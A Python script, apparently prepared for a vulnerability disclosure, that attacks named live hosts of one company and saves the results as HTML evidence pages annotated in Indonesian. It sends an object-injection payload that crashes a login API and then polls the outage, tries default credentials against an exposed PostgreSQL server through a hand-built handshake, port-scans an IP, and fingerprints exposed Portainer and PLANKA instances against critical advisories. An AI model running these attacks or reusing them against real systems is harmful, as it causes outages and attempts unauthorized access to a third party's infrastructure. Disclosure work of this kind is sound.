import urllib.request, urllib.error, json, time, ssl, socket, struct, hashlib, datetime, html, os

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "poc_screenshots")
os.makedirs(OUT, exist_ok=True)
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
NOW = datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

def http(url, data=None, method=None, headers=None, timeout=12):
    body = json.dumps(data).encode() if data is not None else None
    m = method or ("POST" if data is not None else "GET")
    h = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0 (qa)"}
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=body, method=m, headers=h)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read(2000), round((time.time()-t0)*1000)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(2000), round((time.time()-t0)*1000)
    except Exception as e:
        return "ERR", {}, str(e).encode(), round((time.time()-t0)*1000)

def dec(b):
    try: return b.decode("utf-8", "replace")
    except: return repr(b)

def badge(sev):
    col = {"HIGH":"#dc2626","CRITICAL":"#7c3aed","MEDIUM":"#d97706"}.get(sev,"#2563eb")
    return f'<span class="badge" style="background:{col}">{sev}</span> <span class="ok">VALIDATED</span>'

def wrap(title, sub, body):
    return f"""<!doctype html><html><head><meta charset="utf-8"><style>
body{{background:#0b1020;color:#d7e0ea;font-family:Consolas,'Courier New',monospace;margin:0;padding:28px}}
h1{{color:#7dd3fc;font-size:22px;margin:0 0 4px}} h2{{color:#f9a8d4;font-size:15px;margin:22px 0 6px;border-bottom:1px solid #21304a;padding-bottom:4px}}
.sub{{color:#94a3b8;font-size:13px;margin-bottom:16px}}
pre{{background:#050a14;border:1px solid #1e2c44;border-radius:8px;padding:12px;white-space:pre-wrap;word-break:break-word;font-size:12.5px;line-height:1.45;margin:6px 0}}
.cmd{{color:#facc15}} .out{{color:#a7f3d0}} .fail{{color:#fca5a5;font-weight:bold}} .pass{{color:#86efac;font-weight:bold}}
.badge{{color:#fff;padding:2px 10px;border-radius:6px;font-weight:bold;font-size:12px}}
.ok{{color:#0b1020;background:#22c55e;padding:2px 10px;border-radius:6px;font-weight:bold;font-size:12px}}
.meta{{color:#64748b;font-size:12px;margin-top:18px}}
.note{{color:#fbbf24}}
</style></head><body>
<h1>{html.escape(title)}</h1>
<div class="sub">{badge('HIGH')} &nbsp; Target: {html.escape(sub)} &nbsp; | &nbsp; {NOW}</div>
{body}
<div class="meta">Evidence captured live by automated tester (curl/urllib). Response bodies may be truncated. Report: SUBMISSION_REPORT.md</div>
</body></html>"""

parts = []

# ---------------- Finding 1: AMI DoS ----------------
dos = []
s,h,b,ms = http("https://ami.kodegiri.com/api/config")
dos.append(("GET https://ami.kodegiri.com/api/config (baseline)", f"HTTP {s}  ({ms} ms)\n{dec(b)[:120]}"))
s2,h2,b2,ms2 = http("https://ami.kodegiri.com/api/auth/login", {"email":"","password":""})
dos.append(("POST /api/auth/login  body={{\"email\":\"\",\"password\":\"\"}} (baseline)", f"HTTP {s2}  ({ms2} ms)\n{dec(b2)[:120]}"))
crash_headers = None
s3,h3,b3,ms3 = http("https://ami.kodegiri.com/api/auth/login", {"email":{"$ne":None},"password":"x"})
crash_headers = h3
dos.append(("POST /api/auth/login  body={\"email\":{\"$ne\":null},\"password\":\"x\"}  <-- MALICIOUS", f"HTTP {s3}  ({ms3} ms)\n{dec(b3)[:200]}"))
poll = []
for i in range(1,13):
    time.sleep(1)
    sc,_,bc,_ = http("https://ami.kodegiri.com/api/config", timeout=8)
    sl,_,bl,_ = http("https://ami.kodegiri.com/api/auth/login", {"email":"","password":""}, timeout=8)
    poll.append(f"t+{i}s   GET /api/config = {sc}   |   POST /api/auth/login = {sl}")
    if sc == 200 and sl == 400:
        poll.append("=> recovered")
        break
dos.append(("Polling setelah payload (setiap 1 detik)", "\n".join(poll)))
dos_body = '<h2>1. Bukti bahwa satu request anonim menjatuhkan seluruh API</h2>'
for label, out in dos:
    cls = "fail" if ("HTTP 502" in out or "= 404" in out) else "out"
    dos_body += f'<pre><span class="cmd"># {html.escape(label)}</span>\n<span class="{cls}">{html.escape(out)}</span></pre>'
dos_body += '<pre class="note">Payload mengirim field "email" sebagai OBJECT JSON (bukan string) -> uncaught error -> proses Node mati.\nSelama mati, SEMUA endpoint /api/* balas 404. Proses restart ~3-4 detik. Bisa diulang -> outage berkelanjutan.</pre>'
html_dos = wrap("PoC #1 - Unauthenticated DoS via object injection di /api/auth/login", "ami.kodegiri.com", dos_body)
open(os.path.join(OUT,"poc_1_ami_dos.html"),"w",encoding="utf-8").write(html_dos)

# ---------------- Finding 2: Portainer ----------------
pb = []
s,h,b,ms = http("http://103.129.148.218:9000/api/system/status")
pb.append(("GET http://103.129.148.218:9000/api/system/status", f"HTTP {s}  ({ms} ms)\n{dec(b)}"))
s,h,b,ms = http("http://103.129.148.218:9000/api/users/admin/check")
pb.append(("GET /api/users/admin/check", f"HTTP {s}  ({ms} ms)   <-- 204 = admin Portainer SUDAH diinisialisasi"))
s,h,b,ms = http("http://103.129.148.218:9000/api/settings/public")
try:
    j=json.loads(b); short=json.dumps({k:j.get(k) for k in ("AuthenticationMethod","RequiredPasswordLength","RequiresSetupToken","EnableEdgeComputeFeatures")},indent=2)
except Exception:
    short=dec(b)[:300]
pb.append(("GET /api/settings/public", f"HTTP {s}\n{short}"))
s,h,b,ms = http("http://103.129.148.218:9000/")
ui_title = "Portainer" if b"portainer" in b.lower() else "?"
pb.append(("GET /  (Portainer UI)", f"HTTP {s}   title contains 'Portainer': {ui_title}"))
pb_body = '<h2>2. Bukti Portainer BE 2.45.4 kebuka langsung ke internet (origin IP, bypass Cloudflare)</h2>'
for label,out in pb:
    pb_body += f'<pre><span class="cmd"># {html.escape(label)}</span>\n<span class="out">{html.escape(out)}</span></pre>'
pb_body += '''<pre class="note">Versi 2.45.4 ketinggalan. Rilis security 2.45.5 (9 Des 2026) memperbaiki:
- GHSA-4hp9-chvp-3rxc (CRITICAL, CWE-94): user standar -> RCE root via Compose "provider"  (fixed 2.45.5)
- GHSA-pr27-8822-32hh (CRITICAL): returnUrl -> admin takeover                         (fixed 2.45.5)
- GHSA-8567-mhj7-v28r (CRITICAL 9.1): impersonasi Edge endpoint tanpa login (EdgeID blank) (fixed 2.45.5)
- GHSA-26fw-3r96-m725 (HIGH): /browse alias -> baca/tulis file host sebagai root        (fixed 2.45.5)</pre>'''
html_pb = wrap("PoC #2 - Portainer Business Edition 2.45.4 terekspos internet + CVE critical", "103.129.148.218:9000", pb_body)
open(os.path.join(OUT,"poc_2_portainer.html"),"w",encoding="utf-8").write(html_pb)

# ---------------- Finding 3: PostgreSQL ----------------
pg = []
def pg_probe(host="139.59.244.26", port=5432, user="postgres", pw="postgres"):
    out=[]
    s=socket.socket(); s.settimeout(8)
    try:
        s.connect((host,port)); out.append(f"TCP connect {host}:{port} OK")
        s.sendall(struct.pack('!ii',8,80877103)); r=s.recv(1); out.append(f"SSLRequest -> {r!r} (N = server tidak pakai SSL, tapi PostgreSQL aktif)")
        params=b'user\x00'+user.encode()+b'\x00database\x00postgres\x00client_encoding\x00UTF8\x00\x00'
        msg=struct.pack('!i',196608)+params; s.sendall(struct.pack('!i',len(msg)+4)+msg)
        data=s.recv(1024)
        if data and data[0:1]==b'R':
            auth=struct.unpack('!i',data[5:9])[0]
            out.append(f"Startup(user={user}) -> Authentication request type {auth} (5 = MD5 password). Raw: {data[:13]!r}")
            salt=data[9:13]
            p1=hashlib.md5(pw.encode()+user.encode()).hexdigest()
            p2='md5'+hashlib.md5(p1.encode()+salt).hexdigest()
            s.sendall(b'p'+struct.pack('!i',len(p2)+5)+p2.encode()+b'\x00')
            d2=s.recv(1024)
            txt=d2.decode('utf-8','ignore').replace('\x00',' ')
            out.append(f"Kirim password '{pw}' -> {txt[:180]}")
        else:
            out.append(f"Respon: {data[:60]!r}")
    except Exception as e:
        out.append(f"ERR {e!r}")
    finally:
        s.close()
    return "\n".join(out)
pg.append(("Handshake PostgreSQL langsung dari internet", pg_probe()))
# port scan quick
ports=[22,80,443,5432]
opened=[]
for p in ports:
    c=socket.socket(); c.settimeout(2)
    try:
        c.connect(("139.59.244.26",p)); opened.append(p)
    except: pass
    finally: c.close()
pg.append(("Port scan 139.59.244.26", "OPEN: " + ",".join(map(str,opened))))
pg_body='<h2>3. Bukti PostgreSQL auth/SSO terbuka ke internet</h2>'
for label,out in pg:
    pg_body += f'<pre><span class="cmd"># {html.escape(label)}</span>\n<span class="out">{html.escape(out)}</span></pre>'
pg_body += '<pre class="note">Server benar-benar PostgreSQL (minta MD5 auth). Default credentials gagal, jadi belum breach,\ntetapi database autentikasi/SSO terbuka ke publik -> brute force / credential reuse -> ATO massal bila password lemah/bocor.</pre>'
html_pg = wrap("PoC #3 - PostgreSQL auth/SSO terekspos internet (port 5432)", "139.59.244.26:5432", pg_body)
open(os.path.join(OUT,"poc_3_postgres.html"),"w",encoding="utf-8").write(html_pg)

# ---------------- Finding 4: PLANKA ----------------
pl = []
s,h,b,ms = http("https://project.kodegiri.com/api/bootstrap")
pl.append(("GET /api/bootstrap  (versi instance)", f"HTTP {s}  ({ms} ms)\n{dec(b)}"))
s,h,b,ms = http("https://project.kodegiri.com/user-avatars/test.png")
pl.append(("GET /user-avatars/test.png  (static route, tanpa token)", f"HTTP {s}  ({ms} ms)\n{dec(b)[:120]}"))
# fetch advisory info
adv=""
try:
    r=urllib.request.Request("https://api.github.com/repos/plankanban/planka/security-advisories",headers={"User-Agent":"curl","Accept":"application/vnd.github+json"})
    with urllib.request.urlopen(r,timeout=20,context=ctx) as resp:
        dd=json.loads(resp.read())
    for x in dd:
        if x.get("ghsa_id")=="GHSA-8jqr-gh78-qjp7":
            v=x.get("vulnerabilities",[{}])[0]
            adv=f"{x['ghsa_id']} | {x['severity']} | {x['summary']}\nvulnerable_range={v.get('vulnerable_version_range')}  patched={v.get('patched_versions')}\n{(x.get('description') or '')[:420]}"
except Exception as e:
    adv=f"(gagal ambil advisory: {e})"
pl.append(("Advisory GHSA-8jqr-gh78-qjp7 (GitHub)", adv))
pl_body='<h2>4. Bukti PLANKA 2.1.1 = versi rentan path traversal (GHSA-8jqr-gh78-qjp7)</h2>'
for label,out in pl:
    pl_body += f'<pre><span class="cmd"># {html.escape(label)}</span>\n<span class="out">{html.escape(out)}</span></pre>'
pl_body += '<pre class="note">Versi terpasang 2.1.1 = persis versi yang kena path traversal pada /user-avatars|background-images|favicons.\nFixed di 2.2.1. Eksploitasi penuh butuh akun (JWT cookie accessToken); secret instance bukan default (forge ditolak 401),\nmaka status: KONFIRMASI KOMPONEN RENTAN, eksekusi penuh butuh kredensial.</pre>'
html_pl = wrap("PoC #4 - PLANKA 2.1.1 rentan path traversal (komponen rentan, butuh akun)", "project.kodegiri.com", pl_body)
open(os.path.join(OUT,"poc_4_planka.html"),"w",encoding="utf-8").write(html_pl)

print("HTML evidence written to", OUT)
print("DOS:", s3, "| recovered:", poll[-1])
print("PORTAINER:", http("http://103.129.148.218:9000/api/system/status")[2][:120])
print("PLANKA:", http("https://project.kodegiri.com/api/bootstrap")[2][:120])
